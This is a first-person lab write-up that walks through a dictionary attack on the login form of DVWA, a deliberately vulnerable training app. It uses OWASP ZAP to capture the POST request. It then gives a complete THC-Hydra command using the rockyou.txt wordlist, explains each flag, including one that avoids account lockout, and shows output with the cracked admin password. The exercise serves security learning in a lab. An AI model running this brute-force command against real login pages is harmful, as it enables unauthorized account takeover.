As I was reading about Attack Methods, I was reminded that THC-Hydra could be used to submit usernames/passwords against login forms and seeing as how I have a laptop with Kali Linux installed with OWASP ZAP and THC-HYDRA already included, I grabbed that beast and sat down to use a tool I've used before in a slightly different way. Here's a bit of information about how I was able to target and crack the initial login page for DVWA.

# Objective
To use THC-HYDRA to perform a dictionary attack against a login page (form)

# Requirements
* A Target - DVWA (192.168.0.45)
* An Attacker - Kali Linux OWASP ZAP (localhost:8081) and THC-HYDRA
* To setup ZAP as a proxy read [this](https://andrewedstrom.com/zap-foxyproxy/) page - I changed to port to 8081
* A dictionary of Usernames - however, I'll use a known login name (admin)
* A dictionary of Passwords - /usr/share/wordlists/rockyou.txt (I've previously extracted the source file)

# Background
Dictionary Attack: trying predefined words contained in a wordlist against a username and/or password

The simplistic explination of this exercise is to automate submitting the username (admin) and every password in a world list (rockyou.txt) until we find a successful combination.

# Process
1. We need t capture some information before we can go ahead. Visit the DVWA login page with ZAP acting as a proxy. Login using ADMIN and 1234 as the credentials.
2. Switch to ZAP and look for the POST method in the bottom (should be near the end of the list, and click on it.
3. in the top right frame, look at the request information. This is mine:

> POST http://192.168.0.45/dvwa/login.php HTTP/1.1
> Proxy-Connection: keep-alive
> Content-Length: 40
> Cache-Control: max-age=0
> Origin: http://192.168.0.45
> Upgrade-Insecure-Requests: 1
> Content-Type: application/x-www-form-urlencoded
> User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/68.0.3440.106 Safari/537.36
> Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8
> Referer: http://192.168.0.45/dvwa/login.php
> Accept-Language: en-CA,en-GB;q=0.9,en-US;q=0.8,en;q=0.7
> Cookie: security=high; PHPSESSID=752813f78e9f8193e1020654aba1db28
> Host: 192.168.0.45

4. The information that you need is all in the request, and I'm going to try to break down the information that you're looking for, but I can't color code it due to platform limitations. This is the command that we're going to run against the web page form, the explanation will follow.

`hydra  -l admin  -P /usr/share/wordlists/rockyou.txt  -I -e ns  -F  -u  -t 1  -w 10  -v  -V 192.168.0.45  http-post-form   "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed."`

* `hydra` - This is the program that we are running. This doesn't need su permission
* `-l admin` - The login name. if you want to use a file of names, use -L <Path/to/File.name> instead
* `-P /usr/share/wordlists/rockyou.txt` - The password list. -p will let you use a single password instead.
* `-I` - Ignore previous attempt temp files. I have a habit of hitting ctrl+c to cancel attempts. This leaves attempts half-run in a temp file. this saves 10 seconds of waiting if you've previously cancelled an attempt.
* `-e ns` This is two options, n=null (no) passwords and s=same password as the username (admin:admin)
* `-F` - This will finish the run when a successful pair is found. Omit this to run through every possible combination
* `-u` -  tries the first password against all usernames, then the second password against all usernames, instead of attacking the same username a million times. SHOULD keep the user account form getting locked out if you have many usernames to try.
* `-t 1` - Specify the number of threads to dedicate  
* `-w 10` - wait duration (timeout)
* `-v ` - verbose mode 
* `-V ` - show username/password tried
* `192.168.0.45  `- Host website is running on (in request info above) - Can be IP or URL
* `http-post-form `- Method to submit login request (first line of request info above)
* `"/dvwa/login.php` - The actual page the form is on. (first line of request info above)
* `:username=^USER^&password=^PASS^&Login=Login` - Variables in the form, in ZAP, this info should be below the request frame,if not you can inspect the page source and gather from the source code.
* `:F=Login failed."` - F= <text that displays when login fails> (found below the password box on the page that displayed when we failed to login)

When you run the command you should see the usernames and passwords being tried scrolling up the screen. When hydra finds the first successful login, you should see the following message:

> [VERBOSE] Page redirected to http://192.168.0.45/dvwa/index.php
>
> [80][http-post-form] host: 192.168.0.45   login: admin   password: password
>
> [STATUS] attack finished for 192.168.0.45 (valid pair found)
>
> 1 of 1 target successfully completed, 1 valid password found
